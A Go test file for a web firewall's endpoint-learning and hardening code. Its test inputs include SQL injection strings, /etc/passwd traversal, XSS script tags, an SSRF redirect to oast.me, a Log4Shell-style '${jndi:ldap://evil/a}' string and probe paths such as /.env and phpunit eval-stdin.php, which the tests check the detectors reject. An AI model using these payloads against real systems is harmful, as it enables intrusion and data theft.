package sitemap

import (
	"testing"
	"time"
)

func TestInferValueTypeAndTimestamps(t *testing.T) {
	cases := []struct {
		in   string
		want ParamType
	}{
		{"42", TypeInt},
		{"-10086", TypeInt},
		{"1732590000", TypeTimestampS},
		{"1732590000123", TypeTimestampMS},
		{"2026-11-26", TypeDate},
		{"2026-11-26T14:20:00Z", TypeISODatetime},
		{"550e8400-e29b-41d4-a716-446655440000", TypeUUID},
		{"d41d8cd98f00b204e9800998ecf8427e", TypeHash},
		{"true", TypeBool},
		{"3.14", TypeDecimal},
		{"ord_9f8a7c21", TypeAlnumID},
		{"1 union select 1,2,3", TypeString},
	}
	for _, tc := range cases {
		if got := InferValueType(tc.in); got != tc.want {
			t.Fatalf("InferValueType(%q) = %s, want %s", tc.in, got, tc.want)
		}
	}
}

func TestTokenizeURLWithSemicolonMatrixBlocks(t *testing.T) {
	tok := TokenizeURL("/api/v1/orders/10086;ts=1732590000123;vip/detail;jsessionid=AbCd1234Ef56", "id=99&tag=alpha")
	if tok.CanonicalPath != "/api/v1/orders/{int}/detail" {
		t.Fatalf("unexpected canonical path: %s", tok.CanonicalPath)
	}
	if len(tok.Segments) != 5 {
		t.Fatalf("expected 5 segments, got %d", len(tok.Segments))
	}
	orderSeg := tok.Segments[3]
	if orderSeg.Kind != "param" || orderSeg.Key != "{int}" || orderSeg.InferredType != TypeInt {
		t.Fatalf("unexpected order segment: %+v", orderSeg)
	}
	if len(orderSeg.MatrixParams) != 2 {
		t.Fatalf("expected 2 matrix params on order segment, got %d", len(orderSeg.MatrixParams))
	}
	if orderSeg.MatrixParams[0].Location != LocMatrix || orderSeg.MatrixParams[0].Name != "ts" || orderSeg.MatrixParams[0].Type != TypeTimestampMS {
		t.Fatalf("unexpected named matrix param: %+v", orderSeg.MatrixParams[0])
	}
	if orderSeg.MatrixParams[1].Location != LocMatrixPos || orderSeg.MatrixParams[1].Name != "semi[2]" {
		t.Fatalf("unexpected positional matrix param: %+v", orderSeg.MatrixParams[1])
	}
	if tok.Segments[4].MatrixParams[0].Name != "jsessionid" || tok.Segments[4].MatrixParams[0].Type != TypeAlnumID {
		t.Fatalf("unexpected detail matrix param: %+v", tok.Segments[4].MatrixParams[0])
	}
	if len(tok.QueryParams) != 2 || tok.QueryParams[0].Name != "id" || tok.QueryParams[0].Type != TypeInt {
		t.Fatalf("unexpected query params: %+v", tok.QueryParams)
	}
}

func TestCompileAndEvalHardeningRejectsSQLiEvasion(t *testing.T) {
	querySpec := HardeningSpec{
		SiteHost:      "api.example.com",
		CanonicalPath: "/api/v1/orders/{int}",
		Methods:       []string{"GET"},
		Location:      LocQuery,
		ParamName:     "page",
		Type:          TypeInt,
		MaxLen:        10,
		Mode:          "enforce",
		Action:        "block",
	}
	allowed, _, _, err := TestHardeningValue(querySpec, "2")
	if err != nil || !allowed {
		t.Fatalf("expected clean int query value allowed, got allowed=%v err=%v", allowed, err)
	}
	for _, attack := range []string{"1 union select 1,2,3", "1%20union%20select%201", "1' or '1'='1", "2abc"} {
		allowed, _, _, err := TestHardeningValue(querySpec, attack)
		if err != nil {
			t.Fatalf("eval failed for %q: %v", attack, err)
		}
		if allowed {
			t.Fatalf("expected hardened int rule to REJECT %q", attack)
		}
	}

	matrixSpec := HardeningSpec{
		SiteHost:      "api.example.com",
		CanonicalPath: "/api/v1/orders/{int}",
		Methods:       []string{"GET"},
		Location:      LocMatrix,
		ParamName:     "ts",
		SegmentIndex:  3,
		Type:          TypeTimestampMS,
		Mode:          "enforce",
		Action:        "block",
	}
	allowed, _, _, err = TestHardeningValue(matrixSpec, "1732590000123")
	if err != nil || !allowed {
		t.Fatalf("expected valid timestamp_ms matrix value allowed, got allowed=%v err=%v", allowed, err)
	}
	allowed, _, _, err = TestHardeningValue(matrixSpec, "1732590000123 union select 1")
	if err != nil || allowed {
		t.Fatalf("expected SQLi matrix payload rejected, got allowed=%v err=%v", allowed, err)
	}

	pathSpec := HardeningSpec{
		SiteHost:      "api.example.com",
		CanonicalPath: "/api/v1/orders/{int}",
		Methods:       []string{"GET"},
		Location:      LocPath,
		ParamName:     "seg[3]",
		SegmentIndex:  3,
		Type:          TypeInt,
		Mode:          "enforce",
		Action:        "block",
	}
	allowed, _, _, err = TestHardeningValue(pathSpec, "10086")
	if err != nil || !allowed {
		t.Fatalf("expected valid path int allowed, got allowed=%v err=%v", allowed, err)
	}
	allowed, _, _, err = TestHardeningValue(pathSpec, "10086%20or%201=1")
	if err != nil || allowed {
		t.Fatalf("expected path injection rejected, got allowed=%v err=%v", allowed, err)
	}
}

func TestCollectorGatingBoundsAndDrain(t *testing.T) {
	now := time.Now().UTC()
	exp := now.Add(24 * time.Hour)
	policy := &LearningPolicy{
		Revision: 1,
		Sites: map[string]LearningSiteConfig{
			"app.example.com": {Enabled: true, ExpiresAt: &exp, SampleRate: 1.0, MaxEndpoints: 2},
		},
	}
	col := NewCollector()

	// Blocked or 404 requests must never pollute the baseline.
	col.Observe(policy, "app.example.com", "GET", "/wp-login.php", "", "198.51.100.1", 404, false, now)
	col.Observe(policy, "app.example.com", "GET", "/api/orders/1", "id=1 union select 1", "198.51.100.1", 403, true, now)
	if deltas := col.Drain(now, 0); len(deltas) != 0 {
		t.Fatalf("expected 0 deltas from blocked/404 requests, got %d", len(deltas))
	}

	col.Observe(policy, "app.example.com", "GET", "/api/orders/101;ts=1732590000123", "page=1", "198.51.100.2", 200, false, now)
	col.Observe(policy, "app.example.com", "GET", "/api/orders/202;ts=1732590005456", "page=2", "198.51.100.3", 200, false, now)
	col.Observe(policy, "app.example.com", "GET", "/api/users/profile", "", "198.51.100.2", 200, false, now)
	// Exceeds MaxEndpoints=2 -> ignored cleanly.
	col.Observe(policy, "app.example.com", "GET", "/api/overflow/extra", "", "198.51.100.2", 200, false, now)

	deltas := col.Drain(now.Add(time.Minute), 0)
	if len(deltas) != 1 || len(deltas[0].Endpoints) != 2 {
		t.Fatalf("expected 1 site delta bounded to 2 endpoints, got %+v", deltas)
	}
	if len(col.Drain(now.Add(time.Minute), 0)) != 0 {
		t.Fatalf("expected second immediate drain to be empty")
	}
}

func TestCollectorDefaultAlwaysOnAndOptOut(t *testing.T) {
	now := time.Now().UTC()
	policy := &LearningPolicy{
		Revision:       1,
		DefaultEnabled: true,
		Sites: map[string]LearningSiteConfig{
			"paused.example.com": {Enabled: false},
		},
	}
	col := NewCollector()
	col.Observe(policy, "new.example.com", "GET", "/v1/items/42", "sort=asc", "198.51.100.9", 200, false, now)
	col.Observe(policy, "paused.example.com", "GET", "/v1/items/42", "sort=asc", "198.51.100.9", 200, false, now)

	deltas := col.Drain(now.Add(time.Minute), 0)
	if len(deltas) != 1 || deltas[0].Host != "new.example.com" || len(deltas[0].Endpoints) != 1 {
		t.Fatalf("expected only default-enabled site recorded, got %+v", deltas)
	}
}

func TestCollectorAdaptiveSamplingHighVolumeFast(t *testing.T) {
	now := time.Now().UTC()
	policy := &LearningPolicy{Revision: 1, DefaultEnabled: true}
	col := NewCollector()
	start := time.Now()
	const total = 10000
	for i := 0; i < total; i++ {
		col.Observe(policy, "busy.example.com", "GET", "/api/orders/1001", "page=1", "198.51.100.1", 200, false, now)
	}
	elapsed := time.Since(start)
	deltas := col.Drain(now.Add(time.Minute), 0)
	if len(deltas) != 1 || len(deltas[0].Endpoints) != 1 {
		t.Fatalf("expected aggregated endpoint, got %+v", deltas)
	}
	hits := deltas[0].Endpoints[0].Hits
	if hits < total/2 || hits > total*2 {
		t.Fatalf("unexpected weighted hits %d for %d requests", hits, total)
	}
	if elapsed > time.Second {
		t.Fatalf("expected ultra-fast observation for 10k hits, took %s", elapsed)
	}
}

func TestCollectorStaticAssetFilterAndSketch(t *testing.T) {
	now := time.Now().UTC()
	policy := &LearningPolicy{Revision: 1, DefaultEnabled: true}
	col := NewCollector()

	for _, asset := range []string{"/assets/app.8a2f.js", "/styles/main.CSS", "/images/logo.png", "/fonts/inter.woff2", "/favicon.ico", "/robots.txt"} {
		col.Observe(policy, "web.example.com", "GET", asset, "", "198.51.100.1", 200, false, now)
	}
	col.Observe(policy, "web.example.com", "POST", "/api/v1/login.php", "next=/home", "198.51.100.1", 200, false, now)
	col.Observe(policy, "web.example.com", "POST", "/api/v1/login.php", "next=/dash", "198.51.100.2", 200, false, now)
	col.Observe(policy, "web.example.com", "POST", "/api/v1/login.php", "next=/ops", "198.51.100.3", 200, false, now)

	deltas := col.Drain(now, 15*time.Second)
	if len(deltas) != 1 || len(deltas[0].Endpoints) != 1 {
		t.Fatalf("expected static assets filtered and only /api/v1/login.php retained, got %+v", deltas)
	}
	ep := deltas[0].Endpoints[0]
	if ep.DistinctIPEst < 2 || ep.DistinctIPEst > 4 {
		t.Fatalf("expected linear counting sketch ~3 distinct IPs, got %d", ep.DistinctIPEst)
	}
}

func TestCollectorChangeDrivenDrainCadence(t *testing.T) {
	t0 := time.Now().UTC()
	policy := &LearningPolicy{Revision: 1, DefaultEnabled: true}
	col := NewCollector()

	// First observation drains immediately even when minInterval is 15s.
	col.Observe(policy, "cadence.example.com", "GET", "/api/health", "", "198.51.100.1", 200, false, t0)
	if deltas := col.Drain(t0, 15*time.Second); len(deltas) != 1 {
		t.Fatalf("expected initial drain immediately, got %d", len(deltas))
	}

	// Same already-known route (fast-path cache hit) -> steady-state backoff to 120s.
	col.Observe(policy, "cadence.example.com", "GET", "/api/health", "", "198.51.100.1", 200, false, t0.Add(20*time.Second))
	if deltas := col.Drain(t0.Add(20*time.Second), 15*time.Second); len(deltas) != 0 {
		t.Fatalf("expected steady-state unchanged route to defer until 120s, got %d", len(deltas))
	}
	if deltas := col.Drain(t0.Add(125*time.Second), 15*time.Second); len(deltas) != 1 {
		t.Fatalf("expected steady-state route to flush at 125s, got %d", len(deltas))
	}

	// Brand-new route unlocks fast 15s drain.
	col.Observe(policy, "cadence.example.com", "GET", "/api/orders/123", "", "198.51.100.2", 200, false, t0.Add(141*time.Second))
	if deltas := col.Drain(t0.Add(141*time.Second), 15*time.Second); len(deltas) != 1 {
		t.Fatalf("expected new route to drain at 16s delta, got %d", len(deltas))
	}
}

func TestHygieneFiltersAttackPathsBinaryGarbageAndPayloads(t *testing.T) {
	dirtyPaths := []string{
		"/.env",
		"/.git/HEAD",
		"/.well-known/acme-challenge/../../etc/passwd",
		"/wp-content/plugins/akismet/readme.txt",
		"/bitrix/redirect.php",
		"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
		"/assets/archive/routes.json.bak",
		"/cgi-bin/luci",
		"/actuator/env",
		"/foo/%2e%2e/etc/passwd",
		"/\x04\x7f\x18",
		"/api/<script>alert(1)</script>",
	}
	for _, p := range dirtyPaths {
		if !IsSuspiciousPath(p) {
			t.Fatalf("expected IsSuspiciousPath(%q) = true", p)
		}
	}

	cleanPaths := []string{
		"/",
		"/api/v1/login.php",
		"/api/mall/orders/123",
		"/v1/chat/completions",
		"/api/v1/orders/10086;ts=1732590000123",
		"/cms/posts/42",
	}
	for _, p := range cleanPaths {
		if IsSuspiciousPath(p) {
			t.Fatalf("expected IsSuspiciousPath(%q) = false", p)
		}
	}

	dirtyParams := [][2]string{
		{"file", "../../../../../../etc/passwd"},
		{"q", "jet' UNION SELECT 1,1,'u','u',(sqlite_version())"},
		{"keyword", "' OR '1'='1"},
		{"page", `3"><script>alert(document.domain)</script>`},
		{"redirect_uri", "http://127.0.0.1:80@oast.me"},
		{"action", "inspectMBean"},
		{"cmd", "${jndi:ldap://evil/a}"},
		{"bad name", "123"},
	}
	for _, tc := range dirtyParams {
		if !IsSuspiciousParam(tc[0], tc[1]) {
			t.Fatalf("expected IsSuspiciousParam(%q, %q) = true", tc[0], tc[1])
		}
	}

	cleanParams := [][2]string{
		{"page", "2"},
		{"keyword", "coldchain beef"},
		{"redirect_uri", "https://mall.example.com/callback"},
		{"action", "list"},
	}
	for _, tc := range cleanParams {
		if IsSuspiciousParam(tc[0], tc[1]) {
			t.Fatalf("expected IsSuspiciousParam(%q, %q) = false", tc[0], tc[1])
		}
	}
}

func TestCollectorScopesSuspiciousSourcesAndKeepsSuccessfulRoutes(t *testing.T) {
	now := time.Now().UTC()
	policy := &LearningPolicy{Revision: 1, DefaultEnabled: true}
	col := NewCollector()

	col.Observe(policy, "app.example.com", "GET", "/old-path", "", "198.51.100.10", 302, false, now)
	col.RecordSuspiciousIP("APP.EXAMPLE.COM.", "198.51.100.11", now)
	col.Observe(policy, "app.example.com", "GET", "/internal", "", "198.51.100.11", 200, false, now)
	col.Observe(policy, "spa.example.com", "GET", "/workspace", "", "198.51.100.11", 200, false, now)

	for i := 0; i < clientErrTaintThreshold; i++ {
		col.Observe(policy, "spa.example.com", "GET", "/unknown", "", "198.51.100.20", 404, false, now)
	}
	col.Observe(policy, "spa.example.com", "GET", "/still-unknown", "", "198.51.100.20", 200, false, now.Add(time.Second))
	col.Observe(policy, "spa.example.com", "GET", "/dashboard", "", "198.51.100.21", 200, false, now.Add(2*time.Second))
	col.Observe(policy, "spa.example.com", "GET", "/", "", "198.51.100.21", 200, false, now.Add(3*time.Second))
	col.Observe(policy, "spa.example.com", "GET", "/api/v1/products", "page=1", "198.51.100.21", 200, false, now.Add(4*time.Second))

	for i := 0; i < 20; i++ {
		col.Observe(policy, "burst.example.com", "GET", "/page-"+string(rune('a'+i)), "", "198.51.100.30", 200, false, now)
	}

	deltas := col.Drain(now.Add(time.Minute), 0)
	byHost := map[string]SiteDelta{}
	for _, d := range deltas {
		byHost[d.Host] = d
	}
	if _, polluted := byHost["app.example.com"]; polluted {
		t.Fatalf("redirects or tainted-source requests entered the sitemap: %+v", byHost["app.example.com"])
	}
	spa := byHost["spa.example.com"]
	if len(spa.Endpoints) != 4 {
		t.Fatalf("expected clean paths to survive another site's taint and local errors: %+v", spa.Endpoints)
	}
	burst := byHost["burst.example.com"]
	if len(burst.Endpoints) != maxNewEndpointsPerIP {
		t.Fatalf("expected %d routes before the source limit, got %d", maxNewEndpointsPerIP, len(burst.Endpoints))
	}
}
